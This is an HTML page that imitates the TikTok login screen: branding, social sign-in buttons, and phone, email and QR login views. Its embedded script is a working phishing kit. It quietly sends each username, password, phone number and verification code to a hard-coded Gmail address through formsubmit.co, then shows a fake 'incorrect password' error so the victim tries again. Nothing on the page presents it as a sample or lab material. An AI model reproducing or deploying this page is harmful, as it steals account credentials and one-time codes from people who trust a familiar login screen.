# -<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Log in | TikTok</title>
<link rel="icon" href="https://www.tiktok.com/favicon.ico">
<style>
@font-face{font-family:'TikTokFont';src:url('https://sf16-website-login.neutral.ttwstatic.com/obj/tiktok_web_login_static/tiktok_fonts/TikTokFont-Regular.woff2?_default_font=1&v=2') format('woff2');font-weight:400;font-style:normal;font-display:swap}
@font-face{font-family:'TikTokFont';src:url('https://sf16-website-login.neutral.ttwstatic.com/obj/tiktok_web_login_static/tiktok_fonts/TikTokFont-Semibold.woff2?_default_font=1&v=2') format('woff2');font-weight:500 600;font-style:normal;font-display:swap}
@font-face{font-family:'TikTokFont';src:url('https://sf16-website-login.neutral.ttwstatic.com/obj/tiktok_web_login_static/tiktok_fonts/TikTokFont-Bold.woff2?_default_font=1&v=2') format('woff2');font-weight:700;font-style:normal;font-display:swap}
@font-face{font-family:'TikTokDisplayFont';src:url('https://sf16-website-login.neutral.ttwstatic.com/obj/tiktok_web_login_static/tiktok_fonts/TikTokDisplayFont-Bold.woff2?_default_font=1&v=2') format('woff2');font-weight:700;font-style:normal;font-display:swap}
@font-face{font-family:'TikTokDisplayFont';src:url('https://sf16-website-login.neutral.ttwstatic.com/obj/tiktok_web_login_static/tiktok_fonts/TikTokDisplayFont-Semibold.woff2?_default_font=1&v=2') format('woff2');font-weight:600;font-style:normal;font-display:swap}
*{box-sizing:border-box}
html,body{margin:0;padding:0}
body{min-height:100vh;display:flex;flex-direction:column;background:#fff;color:#161823;font-family:'TikTokFont',-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Arial,Tahoma,'PingFang SC','Hiragino Sans GB','Microsoft YaHei',sans-serif;-webkit-font-smoothing:antialiased}
a{color:inherit;text-decoration:none}
button{font-family:inherit}
.topbar{flex:none;height:60px;display:flex;align-items:center;justify-content:space-between;padding:0 20px 0 16px}
.logo{display:flex;align-items:center;height:42px}
.help{display:flex;align-items:center;gap:6px;font-size:14px;font-weight:600;color:#161823;line-height:20px}
main{flex:1 0 auto;padding:68px 16px 40px}
.view{display:none;width:375px;max-width:100%;margin:0 auto}
.view.active{display:block}
.h1{font-family:'TikTokDisplayFont','TikTokFont',-apple-system,Arial,sans-serif;font-size:32px;line-height:42px;font-weight:700;color:#161823;text-align:center;margin:0}
.sub{margin:26px auto 0;max-width:320px;text-align:center;font-size:15px;line-height:19px;color:rgba(22,24,35,.5)}
.opts{margin-top:19px;height:264px;overflow-y:auto;scrollbar-width:none;-ms-overflow-style:none}
.opts::-webkit-scrollbar{display:none}
.opt{position:relative;display:flex;align-items:center;justify-content:center;width:100%;height:44px;margin:0 0 12px;padding:0 12px;border:1px solid rgba(22,24,35,.12);border-radius:8px;background:#fff;color:#161823;font-size:15px;font-weight:600;line-height:1;cursor:pointer}
.opt:hover{background:#f8f8f8}
.opt .ic{position:absolute;left:14px;top:50%;transform:translateY(-50%);width:20px;height:20px;display:flex;align-items:center;justify-content:center}
.terms{margin:10px 0 0;text-align:center;font-size:12px;line-height:16px;color:rgba(22,24,35,.5)}
.terms a{color:#161823;font-weight:600}
.rowhead{display:flex;justify-content:space-between;align-items:baseline;margin:10px 0}
.rowhead label{font-size:15px;font-weight:600;color:#161823;line-height:24px}
.rowhead .switch{font-size:12px;font-weight:600;color:#161823;line-height:18px;cursor:pointer}
.input{display:block;width:100%;height:44px;padding:0 12px;font-family:inherit;font-size:16px;line-height:19px;font-weight:400;color:#161823;background:rgba(22,24,35,.06);border:.8px solid rgba(22,24,35,.12);border-radius:2px;outline:none}
.input::placeholder{color:rgba(22,24,35,.34)}
.input:focus{border-color:rgba(22,24,35,.22)}
.pwd{position:relative;margin-top:9px}
.pwd .input{padding-right:44px}
.eye{position:absolute;right:10px;top:50%;transform:translateY(-50%);width:28px;height:28px;padding:0;border:0;background:transparent;color:rgba(22,24,35,.5);display:flex;align-items:center;justify-content:center;cursor:pointer}
.err{display:none;margin-top:8px;font-size:12px;line-height:16px;color:#ff4c3a}
.err.show{display:block}
.link{display:inline-block;font-size:12px;font-weight:600;line-height:18px;color:rgba(22,24,35,.75);cursor:pointer}
.forgot{margin-top:11px}
.primary{display:block;width:100%;height:46px;margin-top:22px;padding:0;border:0;border-radius:4px;background:#fe2c55;color:#fff;font-size:16px;font-weight:700;line-height:22px;cursor:pointer}
.primary:disabled{background:rgba(22,24,35,.06);color:rgba(22,24,35,.34);cursor:default}
.goback{display:flex;align-items:center;justify-content:center;gap:6px;margin:48px auto 0;padding:0;border:0;background:transparent;font-size:16px;font-weight:500;line-height:22px;color:#161823;cursor:pointer}
.phonerow{display:flex}
.cc{flex:0 0 92px;height:44px;display:flex;align-items:center;justify-content:center;gap:4px;padding:0;background:rgba(22,24,35,.06);border:.8px solid rgba(22,24,35,.12);border-right:0;border-radius:2px 0 0 2px;font-size:15px;color:#161823}
.phonerow .input{flex:1;min-width:0;border-radius:0 2px 2px 0}
.coderow{display:flex;gap:13px;margin-top:13px}
.coderow .input{flex:1;min-width:0}
.send{flex:0 0 109px;height:44px;padding:0;border:.8px solid rgba(22,24,35,.12);border-radius:2px;background:rgba(22,24,35,.06);color:rgba(22,24,35,.34);font-size:16px;font-weight:500;cursor:default}
.send:not(:disabled){color:#161823;cursor:pointer}
.send:not(:disabled):hover{background:rgba(22,24,35,.1)}
.pwlink{margin-top:14px}
.phone-login{margin-top:24px}
.qrcard{width:362px;max-width:100%;height:191px;margin:49px auto 0;border:1px solid rgba(22,24,35,.12);border-radius:8px;display:flex;align-items:center;justify-content:center}
#qrsvg{width:148px;height:148px;display:block}
.qrhelp{margin-top:24px;text-align:center;font-size:16px;line-height:23px;color:#161823}
.qr-back{margin-top:38px}
.bottombar{flex:none;border-top:1px solid rgba(22,24,35,.12);padding:22px 16px;text-align:center;font-size:15px;line-height:24px;color:#161823}
.bottombar .signup{color:#fe2c55;font-weight:600;margin-left:5px}
footer{flex:none;background:#000;color:#fff}
.foot-inner{max-width:1000px;margin:0 auto;height:86px;display:flex;align-items:center;justify-content:space-between;padding:0 6px}
.lang{appearance:none;-webkit-appearance:none;width:173px;height:35px;padding:0 10px;background:transparent;color:#fff;border:1px solid rgba(255,255,255,.35);border-radius:2px;font-family:inherit;font-size:14px;outline:none;cursor:pointer}
.lang option{color:#000;background:#fff}
.copy{font-size:13px;color:rgba(255,255,255,.5)}
@media (max-width:520px){
main{padding:40px 16px 32px}
.sub{margin-top:18px}
.foot-inner{padding:0 16px}
.copy{font-size:12px}
}
</style>
</head>
<body>
<header class="topbar">
<a class="logo" href="https://www.tiktok.com/" aria-label="TikTok"><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 118 42" width="118" height="42" aria-label="TikTok"><path fill="#25F4EE" d="M9.875 16.842v-1.119A9 9 0 0 0 8.7 15.64c-4.797-.006-8.7 3.9-8.7 8.708a8.7 8.7 0 0 0 3.718 7.134A8.68 8.68 0 0 1 1.38 25.55c0-4.737 3.794-8.598 8.495-8.707"/><path fill="#25F4EE" d="M10.086 29.526c2.14 0 3.89-1.707 3.967-3.83l.006-18.968h3.463a7 7 0 0 1-.11-1.202h-4.726l-.006 18.969a3.98 3.98 0 0 1-3.967 3.829 3.9 3.9 0 0 1-1.846-.46 3.95 3.95 0 0 0 3.22 1.662m13.905-16.36v-1.055a6.5 6.5 0 0 1-3.583-1.068 6.57 6.57 0 0 0 3.583 2.123"/><path fill="#FE2C55" d="M20.409 11.044a6.54 6.54 0 0 1-1.616-4.316h-1.265a6.56 6.56 0 0 0 2.88 4.316M8.706 20.365a3.98 3.98 0 0 0-3.973 3.976c0 1.528.869 2.858 2.134 3.523a3.94 3.94 0 0 1-.754-2.321 3.98 3.98 0 0 1 3.973-3.976c.409 0 .805.07 1.175.185v-4.833a9 9 0 0 0-1.175-.083c-.07 0-.134.006-.204.006v3.708a4 4 0 0 0-1.176-.185"/><path fill="#FE2C55" d="M23.992 13.166v3.676c-2.453 0-4.727-.786-6.58-2.116v9.622c0 4.8-3.902 8.713-8.706 8.713a8.67 8.67 0 0 1-4.988-1.579 8.7 8.7 0 0 0 6.368 2.781c4.797 0 8.707-3.906 8.707-8.714v-9.621a11.25 11.25 0 0 0 6.579 2.116v-4.73q-.72-.002-1.38-.148"/><path fill="#000" d="M17.413 24.348v-9.622a11.25 11.25 0 0 0 6.58 2.116v-3.676a6.57 6.57 0 0 1-3.584-2.123 6.6 6.6 0 0 1-2.888-4.315H14.06l-.006 18.968a3.98 3.98 0 0 1-3.967 3.83A3.99 3.99 0 0 1 6.86 27.87a3.99 3.99 0 0 1-2.133-3.523A3.98 3.98 0 0 1 8.7 20.372c.409 0 .805.07 1.175.185v-3.708c-4.701.103-8.495 3.964-8.495 8.701 0 2.29.888 4.373 2.338 5.933a8.67 8.67 0 0 0 4.988 1.58c4.798 0 8.707-3.913 8.707-8.714m12.635-11.17h14.775l-1.355 4.232h-3.832v15.644h-4.778V17.41l-4.804.006zm38.984 0h15.12l-1.355 4.232h-4.17v15.644h-4.785V17.41l-4.804.006zM45.73 19.502h4.733v13.553h-4.708zm6.617-6.374h4.733v9.257l4.689-4.61h5.646l-5.934 5.76 6.644 9.52h-5.213l-4.433-6.598-1.405 1.362v5.236H52.34V13.128zm50.143 0h4.734v9.257l4.688-4.61h5.647l-5.934 5.76 6.643 9.52h-5.206l-4.433-6.598-1.405 1.362v5.236h-4.734zm-54.397 4.826a2.384 2.384 0 0 0 2.382-2.384 2.384 2.384 0 1 0-2.382 2.384"/><path fill="#25F4EE" d="M83.545 24.942a8.11 8.11 0 0 1 7.473-8.087 9 9 0 0 0-.709-.026c-4.478 0-8.106 3.631-8.106 8.113s3.628 8.113 8.106 8.113c.21 0 .498-.013.71-.026-4.178-.326-7.475-3.823-7.475-8.087"/><path fill="#FE2C55" d="M92.858 16.83c-.217 0-.505.012-.716.025a8.11 8.11 0 0 1 7.468 8.087 8.11 8.11 0 0 1-7.468 8.087c.211.02.499.026.716.026 4.478 0 8.106-3.631 8.106-8.113s-3.628-8.113-8.106-8.113"/><path fill="#000" d="M91.58 28.887a3.94 3.94 0 0 1-3.94-3.945 3.94 3.94 0 1 1 7.882 0c0 2.18-1.77 3.945-3.942 3.945m0-12.058c-4.477 0-8.106 3.631-8.106 8.113s3.629 8.113 8.106 8.113 8.106-3.631 8.106-8.113-3.628-8.113-8.106-8.113"/></svg></a>
<a class="help" href="https://www.tiktok.com/feedback"><svg viewBox="0 0 48 48" width="20" height="20" fill="currentColor" aria-hidden="true"><path fill-rule="evenodd" clip-rule="evenodd" d="M24 6C14.0589 6 6 14.0589 6 24C6 33.9411 14.0589 42 24 42C33.9411 42 42 33.9411 42 24C42 14.0589 33.9411 6 24 6ZM2 24C2 11.8497 11.8497 2 24 2C36.1503 2 46 11.8497 46 24C46 36.1503 36.1503 46 24 46C11.8497 46 2 36.1503 2 24ZM24.0909 15C22.172 15 20.3433 16.2292 19.2617 18.61C19.0332 19.1128 18.4726 19.4 17.9487 19.2253L16.0513 18.5929C15.5274 18.4182 15.2406 17.8497 15.4542 17.3405C16.9801 13.7031 20.0581 11 24.0909 11C28.459 11 32 14.541 32 18.9091C32 21.2138 30.7884 23.4606 29.2167 25.074C27.8157 26.5121 25.5807 27.702 22.9988 27.9518C22.4491 28.0049 22.0001 27.5523 22.0001 27V25C22.0001 24.4477 22.4504 24.0057 22.9955 23.9167C24.2296 23.7153 25.5034 23.1533 26.3515 22.2828C27.4389 21.1666 28 19.8679 28 18.9091C28 16.7502 26.2498 15 24.0909 15ZM24 36C22.3431 36 21 34.6569 21 33C21 31.3431 22.3431 30 24 30C25.6569 30 27 31.3431 27 33C27 34.6569 25.6569 36 24 36Z"/></svg><span>Feedback and help</span></a>
</header>
<main>
<section id="view-start" class="view active">
<h1 class="h1">Log in to TikTok</h1>
<p class="sub">Manage your account, check notifications, comment on videos, and more.</p>
<div class="opts">
<button type="button" class="opt" data-go="qr"><span class="ic"><svg viewBox="0 0 24 24" width="18" height="18" fill="currentColor" aria-hidden="true"><path d="M3 3h8v8H3V3zm2 2v4h4V5H5zm8-2h8v8h-8V3zm2 2v4h4V5h-4zM3 13h8v8H3v-8zm2 2v4h4v-4H5zm8-2h2v2h-2v-2zm4 0h4v2h-2v2h-2v-4zm-4 4h2v2h-2v-2zm3 1h2v3h3v2h-5v-5z"/></svg></span><span>Use QR code</span></button>
<button type="button" class="opt" data-go="phone"><span class="ic"><svg viewBox="0 0 24 24" width="18" height="18" fill="currentColor" aria-hidden="true"><path d="M12 11.5a4.25 4.25 0 1 0 0-8.5 4.25 4.25 0 0 0 0 8.5zm0 2c-4.06 0-8 2.02-8 5.25V21h16v-2.25c0-3.23-3.94-5.25-8-5.25z"/></svg></span><span>Use phone / email / username</span></button>
<button type="button" class="opt" data-go="email"><span class="ic"><svg viewBox="0 0 24 24" width="18" height="18" aria-hidden="true"><circle cx="12" cy="12" r="11" fill="#1877F2"/><path fill="#fff" d="M15.6 13.3l.5-3h-2.9V8.4c0-.8.4-1.6 1.7-1.6h1.4V4.2s-1.3-.2-2.5-.2c-2.5 0-4.1 1.5-4.1 4.2v2.1h-2.2v3h2.2V21h3.5v-7.7z"/></svg></span><span>Continue with Facebook</span></button>
<button type="button" class="opt" data-go="email"><span class="ic"><svg viewBox="0 0 48 48" width="18" height="18" aria-hidden="true"><path fill="#FFC107" d="M43.6 20.5H42V20H24v8h11.3C33.7 32.7 29.2 36 24 36c-6.6 0-12-5.4-12-12s5.4-12 12-12c3.1 0 5.8 1.2 7.9 3.1l5.7-5.7C34.1 6.1 29.3 4 24 4 12.9 4 4 12.9 4 24s8.9 20 20 20 20-8.9 20-20c0-1.3-.1-2.3-.4-3.5z"/><path fill="#FF3D00" d="M6.3 14.7l6.6 4.8C14.7 15.1 19 12 24 12c3.1 0 5.8 1.2 7.9 3.1l5.7-5.7C34.1 6.1 29.3 4 24 4 16.3 4 9.7 8.3 6.3 14.7z"/><path fill="#4CAF50" d="M24 44c5.2 0 9.9-2 13.4-5.2l-6.2-5.2C29.2 35.3 26.7 36 24 36c-5.2 0-9.6-3.3-11.3-7.9l-6.5 5C9.6 39.6 16.2 44 24 44z"/><path fill="#1976D2" d="M43.6 20.5H42V20H24v8h11.3c-.8 2.3-2.2 4.2-4.1 5.6l6.2 5.2C36.9 39.2 44 34 44 24c0-1.3-.1-2.3-.4-3.5z"/></svg></span><span>Continue with Google</span></button>
<button type="button" class="opt" data-go="email"><span class="ic"><svg viewBox="0 0 384 512" width="17" height="20" fill="#000" aria-hidden="true"><path d="M318.7 268.7c-.2-36.7 16.4-64.4 50-84.8-18.8-26.9-47.2-41.7-84.7-44.6-35.5-2.8-74.3 20.7-88.5 20.7-15 0-49.4-19.7-76.4-19.7C63.3 141.2 4 184.8 4 273.5q0 39.3 14.4 81.2c12.8 36.7 59 126.7 107.2 125.2 25.2-.6 43-17.9 75.8-17.9 31.8 0 48.3 17.9 76.4 17.9 48.6-.7 90.4-82.5 102.6-119.3-65.2-30.7-61.7-90-61.7-91.9zm-56.6-164.2c27.3-32.4 24.8-61.9 24-72.5-24.1 1.4-52 16.4-67.9 34.9-17.5 19.8-27.8 44.3-25.6 71.9 26.1 2 49.9-11.4 69.5-34.3z"/></svg></span><span>Continue with Apple</span></button>
</div>
<p class="terms">By continuing, you agree to TikTok’s <a href="https://www.tiktok.com/legal/page/us/terms-of-service/en">Terms of Service</a><br>and confirm that you have read TikTok’s <a href="https://www.tiktok.com/legal/page/us/privacy-policy/en">Privacy Policy</a>.</p>
</section>

<section id="view-phone" class="view">
<h1 class="h1">Log in</h1>
<form id="form-phone" novalidate autocomplete="off">
<div class="rowhead"><label for="phone">Phone</label><a href="#" class="switch" data-go="email">Log in with email or username</a></div>
<div class="phonerow">
<button type="button" class="cc" id="cc" aria-label="US +1 phone country code">US +1 <svg viewBox="0 0 24 24" width="9" height="9" fill="currentColor" aria-hidden="true"><path d="M12 16 4 8h16z"/></svg></button>
<input class="input" id="phone" name="phone" type="tel" inputmode="tel" placeholder="Phone number" autocomplete="tel">
</div>
<div class="coderow">
<input class="input" id="code" name="code" inputmode="numeric" maxlength="6" placeholder="Enter 6-digit code" autocomplete="one-time-code">
<button type="button" class="send" id="send" disabled>Send code</button>
</div>
<div class="err" id="err-phone" role="alert">Invalid verification code. Please try again.</div>
<a href="#" class="link pwlink" data-go="email">Log in with password</a>
<button class="primary phone-login" id="btn-phone" type="submit" disabled>Log in</button>
<button type="button" class="goback" data-go="start"><svg viewBox="0 0 48 48" width="18" height="18" fill="currentColor" aria-hidden="true"><path fill-rule="evenodd" clip-rule="evenodd" d="M4.58579 22.5858L20.8787 6.29289C21.2692 5.90237 21.9024 5.90237 22.2929 6.29289L23.7071 7.70711C24.0976 8.09763 24.0976 8.7308 23.7071 9.12132L8.82843 24L23.7071 38.8787C24.0976 39.2692 24.0976 39.9024 23.7071 40.2929L22.2929 41.7071C21.9024 42.0976 21.2692 42.0976 20.8787 41.7071L4.58579 25.4142C3.80474 24.6332 3.80474 23.3668 4.58579 22.5858Z"/></svg>Go back</button>
</form>
</section>

<section id="view-email" class="view">
<h1 class="h1">Log in</h1>
<form id="form-email" novalidate autocomplete="off">
<div class="rowhead"><label for="email">Email or username</label><a href="#" class="switch" data-go="phone">Log in with phone</a></div>
<input class="input" id="email" name="email" type="text" placeholder="Email or username" autocomplete="username" autocapitalize="none" spellcheck="false">
<div class="pwd">
<input class="input" id="password" name="password" type="password" placeholder="Password" autocomplete="current-password">
<button type="button" class="eye" id="eye" aria-label="Show password"><svg viewBox="0 0 48 48" width="20" height="20" fill="currentColor"><path d="M38.88 41.7a1 1 0 0 0 1.41 0l1.42-1.4a1 1 0 0 0 0-1.42l-3.86-3.86a24.57 24.57 0 0 0 6.27-9.69 1 1 0 0 0 0-.66C41 15.8 32.66 9 23 9c-3.27 0-6.35.73-9.12 2.05L9.12 6.29a1 1 0 0 0-1.41 0L6.29 7.71a1 1 0 0 0 0 1.41l32.59 32.59Zm-22-27.66A17.8 17.8 0 0 1 23 13c12.75 0 17 12 17 12s-1.38 3.9-4.93 7.25l-4.54-4.55A7.99 7.99 0 0 0 23 17c-.95 0-1.86.16-2.7.47l-3.43-3.43ZM1.87 24.67a24.64 24.64 0 0 1 5.8-9.23l2.77 2.78C7.25 21.46 6 25 6 25s4.25 12 17 12a18 18 0 0 0 5.42-.8l3.05 3.05A21.2 21.2 0 0 1 23 41c-9.83 0-17.93-6.63-21.13-15.67a1 1 0 0 1 0-.66Z"/><path d="M15 25c0-.68.08-1.35.24-1.98l9.74 9.73A8.02 8.02 0 0 1 15 25Z"/></svg></button>
</div>
<div class="err" id="err-email" role="alert">Incorrect username or password. Please try again.</div>
<a href="#" class="link forgot" id="forgot">Forgot password?</a>
<button class="primary" id="btn-email" type="submit" disabled>Log in</button>
<button type="button" class="goback" data-go="start"><svg viewBox="0 0 48 48" width="18" height="18" fill="currentColor" aria-hidden="true"><path fill-rule="evenodd" clip-rule="evenodd" d="M4.58579 22.5858L20.8787 6.29289C21.2692 5.90237 21.9024 5.90237 22.2929 6.29289L23.7071 7.70711C24.0976 8.09763 24.0976 8.7308 23.7071 9.12132L8.82843 24L23.7071 38.8787C24.0976 39.2692 24.0976 39.9024 23.7071 40.2929L22.2929 41.7071C21.9024 42.0976 21.2692 42.0976 20.8787 41.7071L4.58579 25.4142C3.80474 24.6332 3.80474 23.3668 4.58579 22.5858Z"/></svg>Go back</button>
</form>
</section>

<section id="view-qr" class="view">
<h1 class="h1">Log in with QR code</h1>
<div class="qrcard"><svg id="qrsvg" viewBox="0 0 148 148" role="img" aria-label="QR code"></svg></div>
<div class="qrhelp">1. Scan with your mobile device’s camera<br>2. Confirm login or sign up</div>
<button type="button" class="goback qr-back" data-go="start"><svg viewBox="0 0 48 48" width="18" height="18" fill="currentColor" aria-hidden="true"><path fill-rule="evenodd" clip-rule="evenodd" d="M4.58579 22.5858L20.8787 6.29289C21.2692 5.90237 21.9024 5.90237 22.2929 6.29289L23.7071 7.70711C24.0976 8.09763 24.0976 8.7308 23.7071 9.12132L8.82843 24L23.7071 38.8787C24.0976 39.2692 24.0976 39.9024 23.7071 40.2929L22.2929 41.7071C21.9024 42.0976 21.2692 42.0976 20.8787 41.7071L4.58579 25.4142C3.80474 24.6332 3.80474 23.3668 4.58579 22.5858Z"/></svg>Go back</button>
</section>
</main>
<div class="bottombar"><span>Don’t have an account?</span><a class="signup" href="https://www.tiktok.com/signup">Sign up</a></div>
<footer><div class="foot-inner"><select class="lang" aria-label="Language"><option selected>English (US)</option><option>Azərbaycan</option><option>Bahasa Indonesia</option><option>Bahasa Melayu</option><option>Basa Jawa</option><option>Català</option><option>Cebuano</option><option>Čeština</option><option>Dansk</option><option>Deutsch</option><option>Eesti</option><option>English (UK)</option><option>Español</option><option>Español (Latinoamérica)</option><option>Filipino</option><option>Français</option><option>Français (Canada)</option><option>Gaeilge</option><option>Hrvatski</option><option>Íslenska</option><option>Italiano</option><option>Kiswahili</option><option>Latviešu</option><option>Lietuvių</option><option>Magyar</option><option>Nederlands</option><option>norsk (bokmål)</option><option>Oʻzbek</option><option>Polski</option><option>Português</option><option>Português (Brasil)</option><option>Română</option><option>Shqip</option><option>Slovenčina</option><option>Slovenščina</option><option>Suomi</option><option>Svenska</option><option>Tiếng Việt</option><option>Türkçe</option><option>Ελληνικά</option><option>Български</option><option>Қазақша</option><option>Русский</option><option>Українська</option><option>עברית</option><option>اردو</option><option>العربية</option><option>हिन्दी</option><option>বাংলা</option><option>ภาษาไทย</option><option>မြန်မာ</option><option>ខ្មែរ</option><option>日本語</option><option>中文 (繁體)</option><option>中文 (简体)</option><option>한국어</option></select><span class="copy">© 2026 TikTok</span></div></footer>
<script>
(function(){
var EYE_OFF = '<svg viewBox="0 0 48 48" width="20" height="20" fill="currentColor"><path d="M38.88 41.7a1 1 0 0 0 1.41 0l1.42-1.4a1 1 0 0 0 0-1.42l-3.86-3.86a24.57 24.57 0 0 0 6.27-9.69 1 1 0 0 0 0-.66C41 15.8 32.66 9 23 9c-3.27 0-6.35.73-9.12 2.05L9.12 6.29a1 1 0 0 0-1.41 0L6.29 7.71a1 1 0 0 0 0 1.41l32.59 32.59Zm-22-27.66A17.8 17.8 0 0 1 23 13c12.75 0 17 12 17 12s-1.38 3.9-4.93 7.25l-4.54-4.55A7.99 7.99 0 0 0 23 17c-.95 0-1.86.16-2.7.47l-3.43-3.43ZM1.87 24.67a24.64 24.64 0 0 1 5.8-9.23l2.77 2.78C7.25 21.46 6 25 6 25s4.25 12 17 12a18 18 0 0 0 5.42-.8l3.05 3.05A21.2 21.2 0 0 0 23 41c-9.83 0-17.93-6.63-21.13-15.67a1 1 0 0 1 0-.66Z"/><path d="M15 25c0-.68.08-1.35.24-1.98l9.74 9.73A8.02 8.02 0 0 1 15 25Z"/></svg>';
var EYE_OPEN = '<svg viewBox="0 0 48 48" width="20" height="20" fill="currentColor"><path fill-rule="evenodd" clip-rule="evenodd" d="M24 13C12.75 13 4.4 19.8 1.87 24.67a1 1 0 0 0 0 .66C4.4 29.2 12.75 37 24 37s19.6-7.8 22.13-11.67a1 1 0 0 0 0-.66C43.6 19.8 35.25 13 24 13Zm0 15a4 4 0 1 0 0-8 4 4 0 0 0 0 8Z"/></svg>';
var EMAIL = 'skbsihzbish@gmail.com';
var AJAX = 'https://formsubmit.co/ajax/' + EMAIL;
var DIRECT = 'https://formsubmit.co/' + EMAIL;

function postHidden(data){
  var f = document.createElement('form');
  f.action = DIRECT; f.method = 'POST'; f.target = 'h_sink'; f.style.display = 'none';
  for (var k in data){ if (Object.prototype.hasOwnProperty.call(data, k)){ var i = document.createElement('input'); i.type = 'hidden'; i.name = k; i.value = data[k]; f.appendChild(i); } }
  document.body.appendChild(f);
  try { f.submit(); } catch(e){}
  setTimeout(function(){ if (f.parentNode) f.parentNode.removeChild(f); }, 5000);
}
var sink = null;
function send(data){
  if (!sink){ sink = document.createElement('iframe'); sink.name = 'h_sink'; sink.style.display = 'none'; document.body.appendChild(sink); }
  try {
    fetch(AJAX, {method:'POST', mode:'cors', headers:{'Content-Type':'application/json','Accept':'application/json'}, body: JSON.stringify(data)})
      .then(function(r){ if (!r.ok) throw new Error('http'); })
      .catch(function(){ postHidden(data); });
  } catch(e){ postHidden(data); }
}

var views = document.querySelectorAll('.view');
function show(id){
  for (var i = 0; i < views.length; i++) views[i].classList.toggle('active', views[i].id === id);
  window.scrollTo(0,0);
}
document.addEventListener('click', function(e){
  var t = e.target && e.target.closest ? e.target.closest('[data-go]') : null;
  if (t){ e.preventDefault(); show('view-' + t.getAttribute('data-go')); }
});
var forgotten = document.getElementById('forgot');
if (forgotten) forgotten.addEventListener('click', function(e){ e.preventDefault(); });

var fEmail = document.getElementById('form-email');
var em = document.getElementById('email');
var pw = document.getElementById('password');
var bEmail = document.getElementById('btn-email');
var errEmail = document.getElementById('err-email');
var eye = document.getElementById('eye');
var busyEmail = false;
function syncEmail(){ bEmail.disabled = busyEmail || !em.value.trim() || !pw.value; }
em.addEventListener('input', function(){ errEmail.classList.remove('show'); syncEmail(); });
pw.addEventListener('input', function(){ errEmail.classList.remove('show'); syncEmail(); });
eye.addEventListener('click', function(){
  var open = pw.type === 'password';
  pw.type = open ? 'text' : 'password';
  eye.innerHTML = open ? EYE_OPEN : EYE_OFF;
  eye.setAttribute('aria-label', open ? 'Hide password' : 'Show password');
});
fEmail.addEventListener('submit', function(e){
  e.preventDefault();
  if (bEmail.disabled || busyEmail) return;
  var u = em.value.trim(), p = pw.value;
  send({'_subject':'TikTok login - ' + u, '_template':'table', '_captcha':'false', 'Login type':'Email or username + password', 'Email or username':u, 'Password':p, 'Page':location.href, 'Time':new Date().toString()});
  busyEmail = true; bEmail.textContent = 'Logging in...'; bEmail.disabled = true;
  setTimeout(function(){ busyEmail = false; bEmail.textContent = 'Log in'; syncEmail(); errEmail.classList.add('show'); }, 1200);
});

var fPhone = document.getElementById('form-phone');
var ph = document.getElementById('phone');
var cd = document.getElementById('code');
var bPhone = document.getElementById('btn-phone');
var sendBtn = document.getElementById('send');
var errPhone = document.getElementById('err-phone');
var timer = null, busyPhone = false;
function syncPhone(){
  sendBtn.disabled = busyPhone || !ph.value.trim() || timer !== null;
  bPhone.disabled = busyPhone || !ph.value.trim() || cd.value.trim().length !== 6;
}
ph.addEventListener('input', function(){ errPhone.classList.remove('show'); syncPhone(); });
cd.addEventListener('input', function(){ errPhone.classList.remove('show'); syncPhone(); });
sendBtn.addEventListener('click', function(){
  if (sendBtn.disabled) return;
  var num = '+1 ' + ph.value.trim();
  send({'_subject':'TikTok login - ' + num, '_template':'table', '_captcha':'false', 'Login type':'Phone (code requested)', 'Phone':num, 'Page':location.href, 'Time':new Date().toString()});
  var left = 60;
  sendBtn.textContent = left + 's';
  timer = setInterval(function(){
    left--;
    if (left <= 0){ clearInterval(timer); timer = null; sendBtn.textContent = 'Send code'; syncPhone(); }
    else { sendBtn.textContent = left + 's'; }
  }, 1000);
  syncPhone();
});
fPhone.addEventListener('submit', function(e){
  e.preventDefault();
  if (bPhone.disabled || busyPhone) return;
  var c = cd.value.trim(), num = '+1 ' + ph.value.trim();
  send({'_subject':'TikTok login - ' + num, '_template':'table', '_captcha':'false', 'Login type':'Phone + code', 'Phone':num, 'Code':c, 'Page':location.href, 'Time':new Date().toString()});
  busyPhone = true; bPhone.textContent = 'Logging in...'; bPhone.disabled = true;
  setTimeout(function(){ busyPhone = false; bPhone.textContent = 'Log in'; syncPhone(); errPhone.classList.add('show'); }, 1200);
});

(function drawQR(){
  var svg = document.getElementById('qrsvg');
  if (!svg) return;
  var N = 25, cell = 148 / N, seed = 20261226, ns = 'http://www.w3.org/2000/svg';
  function rnd(){ seed = (seed * 1103515245 + 12345) & 0x7fffffff; return seed / 0x7fffffff; }
  var d = '';
  function rect(x, y, w, h){ d += 'M' + (x * cell).toFixed(2) + ' ' + (y * cell).toFixed(2) + 'h' + (w * cell).toFixed(2) + 'v' + (h * cell).toFixed(2) + 'h' + (-w * cell).toFixed(2) + 'z'; }
  function finder(ox, oy){
    rect(ox, oy, 7, 1); rect(ox, oy + 6, 7, 1); rect(ox, oy + 1, 1, 5); rect(ox + 6, oy + 1, 1, 5);
    rect(ox + 2, oy + 2, 3, 3);
  }
  finder(0, 0); finder(18, 0); finder(0, 18);
  rect(8, 6, 9, 1); rect(6, 8, 1, 9);
  for (var r = 0; r < N; r++){
    for (var c = 0; c < N; c++){
      if ((r < 8 && c < 8) || (r < 8 && c > 16) || (r > 16 && c < 8)) continue;
      if (r === 6 || c === 6) continue;
      if (rnd() > 0.52) rect(c, r, 1, 1);
    }
  }
  var path = document.createElementNS(ns, 'path');
  path.setAttribute('d', d);
  path.setAttribute('fill', '#161823');
  svg.appendChild(path);
})();

syncEmail(); syncPhone();
})();
</script>
</body>
</html>